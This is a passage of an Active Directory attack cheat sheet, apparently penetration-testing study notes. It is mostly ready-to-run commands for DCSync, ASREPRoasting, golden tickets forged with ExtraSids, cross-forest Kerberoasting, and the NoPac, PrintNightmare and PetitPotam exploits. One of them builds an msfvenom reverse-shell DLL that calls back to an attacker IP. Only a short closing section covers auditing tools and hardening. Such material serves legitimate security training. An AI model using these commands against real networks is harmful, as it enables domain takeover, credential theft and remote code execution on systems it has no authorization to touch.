mimikatz # privilege::debug
mimikatz # lsadump::dcsync /domain:<DOMAIN> /user:<DOMAIN>\administrator
```

## Privileged Access
### RDP
```powershell
# Enumerate RDP users
Get-NetLocalGroupMember -ComputerName <HOSTNAME> -GroupName "Remote Desktop Users"
```

```bash
# RDP from Linux
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:<PASSWORD>
```
### WinRM / PSRemoting
```powershell
# Enumerate Remote Management Users
Get-NetLocalGroupMember -ComputerName <HOSTNAME> -GroupName "Remote Management Users"

# Connect
$password = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential("<DOMAIN>\<USERNAME>", $password)
Enter-PSSession -ComputerName <HOSTNAME> -Credential $cred
```

```bash
# From Linux
evil-winrm -i <TARGET_IP> -u <USERNAME> -p <PASSWORD>
```
### SQL Server Admin
```powershell
# PowerUpSQL
Import-Module .\PowerUpSQL.ps1
Get-SQLInstanceDomain
Get-SQLQuery -Verbose -Instance "<SQL_IP>,1433" -username "<DOMAIN>\<USERNAME>" -password "<PASSWORD>" -query 'Select @@version'
```

```bash
# mssqlclient.py
mssqlclient.py <DOMAIN>/<USERNAME>@<SQL_IP> -windows-auth

SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami /priv
```
### Kerberos Double Hop Problem
> This catches people off guard. When you authenticate through two hops (attack box → Server A → Server B), the TGS ticket sitting on Server A can't be forwarded to Server B. So your PowerView commands from a WinRM session just die silently.
![Double hop](../images/img_057.png)
#### Workaround 1 — PSCredential Object
Build a credential object inside the remote session and pass it explicitly. This is the simplest fix.
```powershell
$SecPassword = ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('<DOMAIN>\<USERNAME>', $SecPassword)
get-domainuser -spn -credential $Cred | select samaccountname
```
#### Workaround 2 — Register-PSSessionConfiguration
Create a registered session config that runs under your creds. More persistent but requires a WinRM restart.
```powershell
Register-PSSessionConfiguration -Name backupadmsess -RunAsCredential <DOMAIN>\<USERNAME>
Restart-Service WinRM
Enter-PSSession -ComputerName <HOSTNAME> -Credential <DOMAIN>\<USERNAME> -ConfigurationName backupadmsess
klist
```

## Credential Hunting
You'd be surprised how often people store passwords in plain sight. Description fields, SYSVOL scripts, GPP XML — always worth checking.
```powershell
# Passwords in AD Description fields
Get-DomainUser * | Select-Object samaccountname,description | Where-Object {$_.Description -ne $null}

# Accounts with PASSWD_NOTREQD
Get-DomainUser -UACFilter PASSWD_NOTREQD | Select-Object samaccountname,useraccountcontrol
```

```powershell
# SYSVOL scripts (often contain hardcoded credentials)
ls \\<DC_HOSTNAME>\SYSVOL\<DOMAIN>\scripts
cat \\<DC_HOSTNAME>\SYSVOL\<DOMAIN>\scripts\<SCRIPT_NAME>
```
#### Group Policy Preferences (GPP) Passwords
Back in the day (pre-2014), admins could push local admin passwords through Group Policy Preferences. The password was "encrypted" with a publicly-known AES key. Microsoft patched it with MS14-025, but old GPP XML files stick around in SYSVOL forever.
![Groups.xml](../images/img_060.png)
```bash
# Decrypt cpassword from GPP XML
gpp-decrypt <CPASSWORD_VALUE>

# CrackMapExec GPP module
crackmapexec smb <DC_IP> -u <USERNAME> -p <PASSWORD> -M gpp_autologin
```

## ASREPRoasting
> ASREPRoasting targets accounts where **"Do not require Kerberos pre-authentication"** is checked. Without pre-auth, the KDC just hands back an AS-REP encrypted with the user's hash — no password needed to request it. Hashcat mode **18200**.
It's like Kerberoasting's cousin — less common to find, but you don't even need an SPN.
#### From Windows — Rubeus
```powershell
# Enumerate
Get-DomainUser -PreauthNotRequired | select samaccountname,userprincipalname,useraccountcontrol | fl

# Retrieve AS-REP hash
.\Rubeus.exe asreproast /user:<USERNAME> /nowrap /format:hashcat
```
#### From Linux
```bash
# GetNPUsers.py
GetNPUsers.py <DOMAIN>/ -dc-ip <DC_IP> -no-pass -usersfile valid_users.txt

# With credentials (auto-discover ASREPRoastable users)
GetNPUsers.py <DOMAIN>/<USERNAME>:<PASSWORD> -dc-ip <DC_IP> -request

# Crack AS-REP hash
hashcat -m 18200 <HASH_FILE> <WORDLIST>
```

## Domain Trust Attacks
### Trust Enumeration
Trusts define how domains and forests relate to each other. The key thing to understand: **Parent-Child** trusts are automatic, bidirectional, and transitive. **Cross-Link** trusts connect child domains directly. **Forest** trusts go between forest roots and can be one-way. **External** trusts are non-transitive and use SID filtering.
And here's the critical bit — SID filtering is **not** enforced on trusts within the same forest. That's what makes the ExtraSids attack possible.
![Transitive trust](../images/img_065.png)
![Trust types](../images/img_066.png)
```powershell
# AD Module
Get-ADTrust -Filter *

# netdom
netdom query /domain:<DOMAIN> trust
netdom query /domain:<DOMAIN> dc

# PowerView
Get-DomainTrust
Get-DomainTrustMapping
Get-DomainTrust | select SourceName,TargetName,TrustType,TrustDirection
```
BH makes trust mapping really visual. Run the "Map Domain Trusts" query and you'll see all trust relationships at a glance.
![BH trusts](../images/img_067.png)
### ExtraSids Attack — Child to Parent Domain
> The gist: get the **KRBTGT hash** from a child domain (via DCSync), find the **SID of Enterprise Admins** in the parent domain, and forge a Golden Ticket with an ExtraSids claim. That claim tells the parent DC "hey, this user is also in Enterprise Admins" — and it just trusts it because SID filtering is off within a forest.
#### From Windows — Mimikatz
```powershell
# 1. DCSync child domain KRBTGT hash
mimikatz # lsadump::dcsync /user:<CHILD_DOMAIN>\krbtgt

# 2. Get child domain SID
Get-DomainSID

# 3. Get Enterprise Admins SID from parent domain
Get-DomainGroup -Domain <PARENT_DOMAIN> -Identity "Enterprise Admins" | select distinguishedname,objectsid

# 4. Create Golden Ticket with ExtraSids
mimikatz # kerberos::golden /user:hacker /domain:<CHILD_DOMAIN> /sid:<CHILD_SID> /krbtgt:<KRBTGT_HASH> /sids:<EA_SID> /ptt

# 5. Verify access
klist
ls \\<PARENT_DC_FQDN>\c$
```
#### From Linux — Impacket
```bash
# 1. DCSync child domain KRBTGT
secretsdump.py <CHILD_DOMAIN>/<USERNAME>@<CHILD_DC_IP> -just-dc-user <CHILD_NETBIOS>/krbtgt

# 2. Get child domain SID
lookupsid.py <CHILD_DOMAIN>/<USERNAME>@<CHILD_DC_IP> | grep "Domain SID"

# 3. Get Enterprise Admins SID from parent
lookupsid.py <CHILD_DOMAIN>/<USERNAME>@<PARENT_DC_IP> | grep -B12 "Enterprise Admins"

# 4. Create Golden Ticket with ExtraSids
ticketer.py -nthash <KRBTGT_HASH> -domain <CHILD_DOMAIN> -domain-sid <CHILD_SID> -extra-sid <EA_SID> hacker

# 5. Use ticket
export KRB5CCNAME=hacker.ccache
psexec.py <CHILD_DOMAIN>/hacker@<PARENT_DC_FQDN> -k -no-pass -target-ip <PARENT_DC_IP>
```
#### Automated — raiseChild.py
If you just want to go child-to-parent in one shot, `raiseChild.py` handles the whole chain — DCSync, SID lookup, Golden Ticket, shell.
```bash
# Automates: DCSync → SID enum → Golden Ticket → shell
raiseChild.py -target-exec <PARENT_DC_IP> <CHILD_DOMAIN>/<USERNAME>
```
### Cross-Forest Attacks
Cross-forest attacks are more limited (SID filtering blocks ExtraSids), but you can still Kerberoast across a forest trust and look for foreign group memberships.
```powershell
# Enumerate SPNs in trusted forest
Get-DomainUser -SPN -Domain <TARGET_FOREST_DOMAIN> | select SamAccountName

# Kerberoast across forest
.\Rubeus.exe kerberoast /domain:<TARGET_FOREST_DOMAIN> /user:<SPN_USER> /nowrap
```

```bash
# From Linux
GetUserSPNs.py -target-domain <TARGET_FOREST_DOMAIN> <SOURCE_DOMAIN>/<USERNAME>
GetUserSPNs.py -request -target-domain <TARGET_FOREST_DOMAIN> <SOURCE_DOMAIN>/<USERNAME>
```

```powershell
# Foreign group membership
Get-DomainForeignGroupMember -Domain <TARGET_FOREST_DOMAIN>
Convert-SidToName <SID>
```

## Bleeding Edge Vulnerabilities
These are the big CVEs that dropped in 2021 and rocked the AD world. They should be patched everywhere by now, but... they often aren't.
### NoPac — CVE-2021-42278 / CVE-2021-42287
> Two bugs chained together. **CVE-2021-42278** lets you rename a computer account's sAMAccountName to match a DC. **CVE-2021-42287** means the KDC doesn't check if the account still exists after the rename. End result: any domain user can impersonate a DA. Absolutely devastating.
```bash
# Scan for vulnerability
sudo python3 scanner.py <DOMAIN>/<USERNAME>:<PASSWORD> -dc-ip <DC_IP> -use-ldap

# Get SYSTEM shell on DC
sudo python3 noPac.py <DOMAIN>/<USERNAME>:<PASSWORD> -dc-ip <DC_IP> -dc-host <DC_HOSTNAME> -shell --impersonate administrator -use-ldap

# DCSync via NoPac
sudo python3 noPac.py <DOMAIN>/<USERNAME>:<PASSWORD> -dc-ip <DC_IP> -dc-host <DC_HOSTNAME> --impersonate administrator -use-ldap -dump -just-dc-user <DOMAIN>/administrator
```
### PrintNightmare — CVE-2021-1675
Exploits the Print Spooler service to load a malicious DLL as SYSTEM. First check if the spooler is even exposed.
```bash
# Check if Print Spooler is exposed
rpcdump.py @<DC_IP> | egrep 'MS-RPRN|MS-PAR'

# Generate DLL payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ATTACK_IP> LPORT=<PORT> -f dll > payload.dll

# Host payload on SMB share
sudo smbserver.py -smb2support ShareName /path/to/payload.dll

# Execute the exploit
sudo python3 CVE-2021-1675.py <DOMAIN>/<USERNAME>:<PASSWORD>@<DC_IP> '\\<ATTACK_IP>\ShareName\payload.dll'
```
### PetitPotam — CVE-2021-36942
> PetitPotam coerces a DC to authenticate to you via **MS-EFSRPC**. You relay that auth to **AD CS** web enrollment, get a certificate for the DC's machine account, then use PKINIT to request a TGT and DCSync. It's a beautiful chain when it works.
```bash
# Step 1: Start ntlmrelayx targeting AD CS
sudo ntlmrelayx.py -debug -smb2support --target http://<CA_HOSTNAME>/certsrv/certfnsh.asp --adcs --template DomainController

# Step 2: Coerce DC authentication
python3 PetitPotam.py <ATTACK_IP> <DC_IP>

# Step 3: Use captured certificate to get TGT
python3 /opt/PKINITtools/gettgtpkinit.py <DOMAIN>/<DC_HOSTNAME>\$ -pfx-base64 <BASE64_CERT> dc01.ccache

# Step 4: DCSync
export KRB5CCNAME=dc01.ccache
secretsdump.py -just-dc-user <DOMAIN>/administrator -k -no-pass "<DC_HOSTNAME>\$"@<DC_FQDN>
```
#### Alternative — Get NT hash from TGT
```bash
# getnthash.py
python3 /opt/PKINITtools/getnthash.py -key <AS-REP_KEY> <DOMAIN>/<DC_HOSTNAME>\$

# DCSync with machine account hash
secretsdump.py -just-dc-user <DOMAIN>/administrator "<DC_HOSTNAME>\$"@<DC_IP> -hashes aad3c435b514a4eeaad3b935b51304fe:<NT_HASH>
```

## Miscellaneous & Hardening
#### Exchange Group Abuse
The **Exchange Windows Permissions** group can write DACLs to the domain object — meaning they can grant themselves DCSync rights. And **PrivExchange** takes it further: it abuses the PushSubscription feature to force Exchange (which runs as SYSTEM with WriteDacl) to authenticate to you, then you relay that to LDAP.
![Exchange permissions](../images/img_059.png)
#### DNS Enumeration — adidnsdump
```bash
# Dump all DNS records (including tombstoned / hidden)
adidnsdump -u <DOMAIN>\\<USERNAME> ldap://<DC_IP>

# Resolve unknown records
adidnsdump -u <DOMAIN>\\<USERNAME> ldap://<DC_IP> -r
```
#### AD Auditing Tools
| Tool | What it does |
| --- | --- |
| **AD Explorer** | Sysinternals GUI for browsing AD. Take snapshots (File → Create Snapshot) for offline analysis. |
| **PingCastle** | Automated risk assessment. Generates an HTML report with a maturity score. Really useful for scoping. |
| **Group3r** | Scans GPOs for security misconfigs. `group3r.exe -f ` |
| **ADRecon** | Pulls everything into Excel/CSV. Run `.\ADRecon.ps1` and you get a full data dump. |
#### Protected Users Group
```powershell
Get-ADGroup -Identity "Protected Users" -Properties Name,Description,Members
```
Members get these protections: no NTLM auth, no DES/RC4 for Kerberos, no delegation, no credential caching, and TGTs expire after 4 hours. It's one of the most effective hardening measures out there.
#### Hardening Recommendations
| Area | What to do |
| --- | --- |
| **LLMNR/NBT-NS** | Kill it via GPO. Turn on SMB Signing. Deploy 802.1X NAC. |
| **Passwords** | 14+ char passphrases, block seasonal patterns (Winter2024!), fine-grained password policies for service accounts. |
| **Kerberoasting** | gMSAs wherever possible. Long random passwords on remaining SPN accounts. Monitor Event ID 4769. |
| **ACLs** | Run BH audits regularly. Implement the Admin Tier Model. |
| **Privileged Access** | Protected Users group for all admins. PAW workstations. Tier 0/1/2 separation. |
| **Patching** | Patch DCs monthly. Prioritize NoPac, PrintNightmare, PetitPotam, ZeroLogon. |
